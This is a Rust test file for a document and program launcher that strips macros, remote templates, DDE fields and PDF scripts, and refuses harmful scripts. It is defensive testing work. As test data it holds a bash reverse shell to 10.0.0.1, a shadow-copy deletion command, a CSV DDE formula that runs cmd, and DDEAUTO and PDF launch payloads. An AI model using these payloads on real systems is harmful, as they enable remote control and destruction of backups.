// Documents are built in memory, like the inspector's tests. The "macros" are
// placeholder bytes: what matters is whether anything still points at them.

use super::*;
use crate::inspect::zip as zip_reader;
use flate2::Compression;
use flate2::write::ZlibEncoder;
use std::sync::atomic::{AtomicU32,Ordering};

static COUNTER:AtomicU32 = AtomicU32::new(0);

fn write(name:&str,bytes:&[u8]) -> PathBuf {
    let n = COUNTER.fetch_add(1,Ordering::SeqCst);
    let dir = std::env::temp_dir().join(format!("petri-launch-{}-{}",std::process::id(),n));
    let _ = fs::remove_dir_all(&dir);
    fs::create_dir_all(&dir).unwrap();
    let path = dir.join(name);
    fs::write(&path,bytes).unwrap();
    path
}

fn check(name:&str,bytes:&[u8]) -> Report {
    inspect_path(&write(name,bytes),&Limits::default(),Source::Launch).unwrap()
}

fn launch(report:&Report,allowed:&[Feature]) -> Result<Ready,String> {
    prepare(report,&Policy::new(allowed),&Limits::default())
}

fn files_beside(report:&Report) -> usize {
    fs::read_dir(report.path.parent().unwrap()).unwrap().count()
}

fn part(path:&Path,name:&str) -> Option<String> {
    let mut file = fs::File::open(path).unwrap();
    let entries = zip_reader::read_directory(&mut file,1000).unwrap().entries;
    let entry = entries.iter().find(|e| e.name == name)?;
    let mut text = String::new();
    zip_reader::open_entry(&mut file,entry).unwrap().read_to_string(&mut text).unwrap();
    Some(text)
}

const DOCUMENT:&str = r#"<w:document xmlns:w="w"><w:body><w:p>Hello &amp; welcome</w:p></w:body></w:document>"#;
const VBA_RELATION:&str = "http://schemas.microsoft.com/office/2006/relationships/vbaProject";
const VBA_TYPE:&str = "application/vnd.ms-office.vbaProject";

// a Word document whose macro part, its type and its relation can be spelled
// however a test likes
fn docm(macro_part:&str,type_xml:&str,relation:&str) -> Vec<u8> {
    let types = format!(
        r#"<?xml version="1.0"?><Types><Default Extension="xml" ContentType="application/xml"/>{}<Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/></Types>"#,
        type_xml,
    );
    let rels = format!(r#"<Relationships><Relationship Id="rId1" Type="styles" Target="styles.xml"/>{}</Relationships>"#,relation);
    office::write_zip(&[
        ("[Content_Types].xml",types.as_bytes()),
        ("word/document.xml",DOCUMENT.as_bytes()),
        ("word/_rels/document.xml.rels",rels.as_bytes()),
        ("word/styles.xml",b"<styles/>"),
        (macro_part,b"macro code"),
    ]).unwrap()
}

fn ordinary_docm() -> Vec<u8> {
    docm(
        "word/vbaProject.bin",
        &format!(r#"<Default Extension="bin" ContentType="{}"/>"#,VBA_TYPE),
        &format!(r#"<Relationship Id="rId2" Type="{}" Target="vbaProject.bin"/>"#,VBA_RELATION),
    )
}

// ------------------------------------------------------------------- macros

#[test]
fn macros_are_taken_out_and_the_text_is_kept() {
    let report = check("report.docm",&ordinary_docm());
    assert_eq!(report.features(),vec![Feature::Macros]);
    let before = fs::read(&report.path).unwrap();

    let ready = launch(&report,&[]).unwrap();
    assert_eq!(ready.path.file_name().unwrap(),"report (safe copy).docx");
    assert_eq!(ready.removed,vec![Feature::Macros]);
    assert_eq!(part(&ready.path,"word/document.xml").unwrap(),DOCUMENT);
    assert!(part(&ready.path,"word/vbaProject.bin").is_none());
    let types = part(&ready.path,"[Content_Types].xml").unwrap();
    assert!(!types.contains("vbaProject") && !types.contains("macroEnabled"),"{}",types);
    let rels = part(&ready.path,"word/_rels/document.xml.rels").unwrap();
    assert!(!rels.contains("vbaProject") && rels.contains("styles.xml"),"{}",rels);
    // the original is untouched
    assert_eq!(fs::read(&report.path).unwrap(),before);
}

#[test]
fn allowed_macros_open_the_original() {
    let report = check("report.docm",&ordinary_docm());
    let ready = launch(&report,&[Feature::Macros]).unwrap();
    assert_eq!(ready.path,report.path);
    assert_eq!(files_beside(&report),1);
}

#[test]
fn launching_twice_never_overwrites_the_first_copy() {
    let report = check("report.docm",&ordinary_docm());
    let first = launch(&report,&[]).unwrap();
    let second = launch(&report,&[]).unwrap();
    assert_ne!(first.path,second.path);
}

#[test]
fn a_renamed_macro_project_is_still_found() {
    // nothing here says "vbaProject.bin" - only the relation gives it away,
    // and even that is written with an escape
    let relation = r#"<Relationship Id="rId2" Type="http://schemas.microsoft.com/office/2006/relationships/vb&#x61;Project" Target="/word/media/im%61ge1.png"/>"#;
    let report = check("report.docx",&docm("word/media/image1.png","",relation));
    assert!(report.features().contains(&Feature::Macros),"{}",report.to_text());
    let ready = launch(&report,&[]).unwrap();
    assert!(part(&ready.path,"word/media/image1.png").is_none());

    let by_type = format!(r#"<Override PartName="/word/notes.dat" ContentType="{}"/>"#,VBA_TYPE);
    let report = check("report.docx",&docm("word/notes.dat",&by_type,""));
    assert!(part(&launch(&report,&[]).unwrap().path,"word/notes.dat").is_none());
}

#[test]
fn an_index_petri_cannot_read_counts_as_macros() {
    let doctype = r#"<!DOCTYPE x [<!ENTITY a "vbaProject">]><Types/>"#;
    let zip = office::write_zip(&[("[Content_Types].xml",doctype.as_bytes()),("word/document.xml",DOCUMENT.as_bytes())]).unwrap();
    let report = check("odd.docx",&zip);
    assert!(report.features().contains(&Feature::Macros));
    assert!(launch(&report,&[]).is_err());
    assert_eq!(files_beside(&report),1,"nothing may be left behind");
}

#[test]
fn excel_4_macro_sheets_are_refused_rather_than_broken() {
    let types = r#"<Types><Override PartName="/xl/macrosheets/sheet1.xml" ContentType="application/vnd.ms-excel.macrosheet+xml"/></Types>"#;
    let zip = office::write_zip(&[("[Content_Types].xml",types.as_bytes()),("xl/macrosheets/sheet1.xml",b"<x/>")]).unwrap();
    let report = check("sheet.xlsm",&zip);
    assert!(launch(&report,&[]).unwrap_err().contains("Excel 4"));
}

#[test]
fn old_office_files_never_open_with_macros_blocked() {
    // no known extension, so there is nothing to convert it to
    let report = check("old.bin",&[0xD0,0xCF,0x11,0xE0,0xA1,0xB1,0x1A,0xE1,0,0]);
    assert!(launch(&report,&[]).is_err());
    assert_eq!(launch(&report,&[Feature::Macros]).unwrap().path,report.path);
}

#[test]
fn opendocument_macros_are_taken_out() {
    let manifest = r#"<m:manifest xmlns:m="m"><m:file-entry m:full-path="content.xml"/><m:file-entry m:full-path="Basic/Standard/Module1.xml"/></m:manifest>"#;
    let zip = office::write_zip(&[
        ("mimetype",b"application/vnd.oasis.opendocument.text"),
        ("content.xml",b"<text/>"),
        ("Basic/Standard/Module1.xml",b"Sub Main"),
        ("META-INF/manifest.xml",manifest.as_bytes()),
    ]).unwrap();
    let report = check("letter.odt",&zip);
    let ready = launch(&report,&[]).unwrap();
    assert!(part(&ready.path,"Basic/Standard/Module1.xml").is_none());
    let manifest = part(&ready.path,"META-INF/manifest.xml").unwrap();
    assert!(manifest.contains("content.xml") && !manifest.contains("Basic"));
}

// --------------------------------------------------------- remote templates

fn with_template(target:&str) -> Vec<u8> {
    let rels = format!(r#"<Relationships><Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="{}" TargetMode="External"/></Relationships>"#,target);
    office::write_zip(&[
        ("[Content_Types].xml",b"<Types/>"),
        ("word/settings.xml",br#"<w:settings xmlns:w="w" xmlns:r="r"><w:zoom/><w:attachedTemplate r:id="rId9"/></w:settings>"#),
        ("word/_rels/settings.xml.rels",rels.as_bytes()),
    ]).unwrap()
}

#[test]
fn a_remote_template_is_disconnected() {
    let report = check("cv.docx",&with_template("https://example.com/t.dotm"));
    assert_eq!(report.features(),vec![Feature::RemoteContent]);
    let ready = launch(&report,&[]).unwrap();
    assert!(!part(&ready.path,"word/_rels/settings.xml.rels").unwrap().contains("example.com"));
    let settings = part(&ready.path,"word/settings.xml").unwrap();
    assert!(settings.contains("zoom") && !settings.contains("attachedTemplate"));
}

#[test]
fn your_own_template_is_left_alone() {
    let report = check("cv.docx",&with_template("file:///C:/Users/me/Template.dotm"));
    assert_eq!(report.features(),vec![]);
}

#[test]
fn templates_on_other_computers_are_remote() {
    use crate::inspect::office::is_remote;
    for remote in ["http://a/b","HTTPS://a/b","\\\\server\\t.dotm","file://server/t.dotm","file://///server/t.dotm","file:\\\\server\\t.dotm"] {
        assert!(is_remote(remote),"{}",remote);
    }
    for local in ["Template.dotm","C:\\t.dotm","file:///C:\\t.dotm","file:///home/me/t.dotm","file:/home/me/t.dotm"] {
        assert!(!is_remote(local),"{}",local);
    }
}

// ---------------------------------------------------------------------- pdf

#[test]
fn pdf_scripts_and_launches_are_switched_off_without_moving_a_byte() {
    let pdf = b"%PDF-1.7\n1 0 obj << /OpenAction << /S /J#61vaScript /JS (app.alert(1)) >> /Next << /S /Launch /F (cmd.exe) >> >> endobj";
    let report = check("bill.pdf",pdf);
    assert_eq!(report.verdict(),crate::inspect::Verdict::Dangerous);
    let ready = launch(&report,&[Feature::PdfAutoActions]).unwrap();
    assert_eq!(ready.removed,vec![Feature::PdfScripts,Feature::PdfLaunch]);
    let safe = fs::read(&ready.path).unwrap();
    assert_eq!(safe.len(),pdf.len());
    let text = String::from_utf8(safe).unwrap();
    assert!(text.contains("/OpenAction") && text.contains("/lAUNCH") && !text.contains("/JS"),"{}",text);
}

#[test]
fn a_script_in_a_compressed_part_is_found_and_not_opened() {
    let mut encoder = ZlibEncoder::new(Vec::new(),Compression::best());
    encoder.write_all(b"1 0 << /S /JavaScript /JS (x) >>").unwrap();
    let mut pdf = b"%PDF-1.7\n5 0 obj << /Type /ObjStm /Filter /FlateDecode >>\nstream\r\n".to_vec();
    pdf.extend(encoder.finish().unwrap());
    pdf.extend(b"\nendstream");
    let report = check("form.pdf",&pdf);
    assert_eq!(report.features(),vec![Feature::PdfScripts]);
    assert!(launch(&report,&[]).unwrap_err().contains("could not remove"));
    assert_eq!(files_beside(&report),1,"the failed copy must be deleted");
}

// -------------------------------------------------------------------- plans

#[test]
fn ordinary_files_just_open() {
    let report = check("notes.txt",b"hello\n");
    assert_eq!(launch(&report,&[]).unwrap(),Ready { path: report.path.clone(), removed: vec![] });
}

#[test]
fn a_file_swapped_after_the_check_is_not_opened() {
    let report = check("notes.txt",b"hello\n");
    fs::write(&report.path,b"something else\n").unwrap();
    assert!(launch(&report,&[]).unwrap_err().contains("changed"));
}

#[test]
fn programs_and_disguises_never_open_as_documents() {
    let policy = Policy::new(&Feature::ALL);
    assert_eq!(plan(&check("setup.exe",b"MZ\x90\x00"),&policy),Plan::Program);
    assert_eq!(plan(&check("run.desktop",b"[Desktop Entry]\nExec=sh"),&policy),Plan::Program);
    assert!(matches!(plan(&check("invoice.pdf.exe",b"MZ\x90\x00"),&policy),Plan::Refuse(_)));
    assert!(prepare_program(&check("invoice.pdf.exe",b"MZ\x90\x00"),&Limits::default()).is_err());
}

#[test]
fn each_program_gets_the_right_sandbox() {
    let python = recipe(&check("tool",b"#!/usr/bin/env python3\nprint(1)\n")).unwrap();
    assert_eq!((python.image,python.program.as_str()),("python:3-slim","python \"/work/tool\""));
    let binary = recipe(&check("my app",b"\x7FELF")).unwrap();
    assert!(binary.needs_executable_bit);
    assert_eq!(binary.program,"\"/work/my app\"");
    assert_eq!(recipe(&check("setup.exe",b"MZ\x90\x00")),None);
}

#[test]
fn scripts_never_run_outside_a_sandbox() {
    for (name,bytes) in [("a.sh",&b"echo hi\n"[..]),("a.bat",b"echo hi\r\n"),("a.ps1",b"dir\n"),("a.vbs",b"x=1\n"),("tool",b"#!/bin/sh\n")] {
        let report = check(name,bytes);
        assert_eq!(plan(&report,&Policy::default()),Plan::Program,"{}",name);
        assert!(prepare_program(&report,&Limits::default()).unwrap_err().contains("sandbox"),"{}",name);
    }
}

#[test]
fn harmful_scripts_are_not_launched_at_all() {
    let wide:Vec<u8> = "vssadmin delete shadows /all".encode_utf16().flat_map(|c| c.to_le_bytes()).collect();
    for (name,bytes) in [("clean.ps1",wide.as_slice()),("go.sh",b"bash -i >& /dev/tcp/10.0.0.1/99 0>&1\n")] {
        assert!(matches!(plan(&check(name,bytes),&Policy::default()),Plan::Refuse(_)),"{}",name);
    }
    let zip = office::write_zip(&[("install.bat",b"vssadmin delete shadows /all")]).unwrap();
    assert!(matches!(plan(&check("setup.zip",&zip),&Policy::default()),Plan::Refuse(_)));
}

// --------------------------------------------------- docx without any macros

fn docx(body:&str,rels:&str) -> Vec<u8> {
    office::write_zip(&[
        ("[Content_Types].xml",b"<Types/>"),
        ("word/document.xml",format!(r#"<w:document xmlns:w="w" xmlns:r="r"><w:body>{}</w:body></w:document>"#,body).as_bytes()),
        ("word/_rels/document.xml.rels",format!("<Relationships>{}</Relationships>",rels).as_bytes()),
    ]).unwrap()
}

#[test]
fn a_dde_command_cut_into_pieces_is_found_and_removed() {
    let body = r#"<w:p><w:fldChar w:fldCharType="begin"/><w:instrText>DD</w:instrText><w:instrText>E&#65;UTO c:\\x.exe</w:instrText><w:fldChar w:fldCharType="end"/><w:t>Total: 5</w:t></w:p>"#;
    let report = check("invoice.docx",&docx(body,""));
    assert_eq!(report.features(),vec![Feature::Dde],"{}",report.to_text());
    let text = part(&launch(&report,&[]).unwrap().path,"word/document.xml").unwrap();
    assert!(text.contains("Total: 5") && !text.contains("instrText"),"{}",text);
    // ordinary fields are not DDE
    let ordinary = check("a.docx",&docx("<w:instrText>PAGE</w:instrText><w:instrText>ADDED</w:instrText>",""));
    assert_eq!(ordinary.features(),vec![]);
}

#[test]
fn remote_objects_and_pictures_are_cut_off_but_links_stay() {
    let rels = r#"<Relationship Id="r1" Type="x/oleObject" Target="mhtml:https://example.com/a!x" TargetMode="External"/><Relationship Id="r2" Type="x/image" Target="\\server\pic.png" TargetMode="External"/><Relationship Id="r3" Type="x/hyperlink" Target="https://example.org/" TargetMode="External"/>"#;
    let report = check("offer.docx",&docx("",rels));
    assert_eq!(report.features(),vec![Feature::RemoteContent]);
    let rels = part(&launch(&report,&[]).unwrap().path,"word/_rels/document.xml.rels").unwrap();
    assert!(!rels.contains("example.com") && !rels.contains("server") && rels.contains("example.org") && rels.contains("r1"),"{}",rels);
}

// --------------------------------------------------------- ways around it all

#[test]
fn a_pdf_with_junk_in_front_is_still_checked() {
    let report = check("a.pdf",b"junk\n%PDF-1.7\n<< /S /JavaScript /JS (x) >>");
    assert_eq!(report.features(),vec![Feature::PdfScripts]);
}

#[test]
fn a_decoy_stream_does_not_hide_the_real_one() {
    let pack = |text:&[u8]| {
        let mut encoder = ZlibEncoder::new(Vec::new(),Compression::best());
        encoder.write_all(text).unwrap();
        encoder.finish().unwrap()
    };
    let mut pdf = b"%PDF-1.7\n5 0 obj << /Type /ObjStm %stream\n".to_vec();
    pdf.extend(pack(b"1 0 << /Harmless true >>"));
    pdf.extend(b"\n>>\nstream\n");
    pdf.extend(pack(b"1 0 << /S /JavaScript >>"));
    pdf.extend(b"\nendstream");
    assert_eq!(check("a.pdf",&pdf).features(),vec![Feature::PdfScripts]);
}

#[test]
fn a_pdf_petri_cannot_read_fully_is_not_opened() {
    let report = check("a.pdf",b"%PDF-1.7\n5 0 obj << /Type /ObjStm >>\nstream\nnot really compressed\nendstream");
    assert!(launch(&report,&[]).is_err());
    assert!(launch(&report,&[Feature::PdfScripts]).is_ok());
}

#[test]
fn documents_that_are_not_what_they_claim_are_refused() {
    let zip = office::write_zip(&[("a.txt",b"x")]).unwrap();
    let mut prefixed = b"\x01\x02\x03junk".to_vec();
    prefixed.extend(ordinary_docm());
    for (name,bytes) in [("a.pdf",zip.as_slice()),("a.docm",&prefixed),("a.xls",b"<html>")] {
        assert!(matches!(plan(&check(name,bytes),&Policy::default()),Plan::Refuse(_)),"{}",name);
    }
}

#[test]
fn text_formats_office_opens_are_checked_too() {
    for (name,bytes,feature) in [
        ("a.rtf",&b"{\\rtf1{\\*\\temp\r\nlate https://example.com/x}}"[..],Feature::RemoteContent),
        ("a.doc",b"{\\rtf1\\object\\objupdate}",Feature::RemoteContent),
        ("a.rtf",b"{\\rtf1{\\field{\\*\\fldinst{DD}{EAUTO c:\\\\x}}}}",Feature::Dde),
        ("a.csv",b"name,=cmd|'/c calc'!A1\n",Feature::Dde),
        ("a.xml",b"<?xml version='1.0'?><?mso-application progid='Word.Document'?><x/>",Feature::Macros),
    ] {
        assert_eq!(check(name,bytes).features(),vec![feature],"{}",name);
    }
    assert!(check("a.csv",b"name,total\nBob | Ann,-5\nWow!,=SUM(A1)\n").features().is_empty());
}

#[test]
fn opendocument_events_remote_content_and_dde_are_removed() {
    let content = r#"<c xmlns:x="x"><s:event-listener x:href="vnd.sun.star.script:Tool.M?location=share"/><t:dde-source/><d:image x:href="https://example.com/a.png"/><t:a x:href="https://example.org/">link</t:a></c>"#;
    let zip = office::write_zip(&[("mimetype",b"x"),("content.xml",content.as_bytes()),("META-INF/manifest.xml",b"<m/>")]).unwrap();
    let report = check("a.odt",&zip);
    assert_eq!(report.features(),vec![Feature::Macros,Feature::RemoteContent,Feature::Dde]);
    let text = part(&launch(&report,&[]).unwrap().path,"content.xml").unwrap();
    assert!(!text.contains("event-listener") && !text.contains("dde-") && !text.contains("example.com") && text.contains("example.org"),"{}",text);
}

#[test]
fn padding_does_not_hide_a_script_in_an_archive() {
    let mut script = vec![b'#';50_000];
    script.extend(b"\nvssadmin delete shadows /all\n");
    let zip = office::write_zip(&[("setup.bat",&script)]).unwrap();
    assert!(matches!(plan(&check("a.zip",&zip),&Policy::default()),Plan::Refuse(_)));
}

#[test]
fn a_dot_after_the_extension_does_not_hide_a_script() {
    assert!(names::is_script_name("a.bat. ") && names::is_script_name("A.PS1"));
}
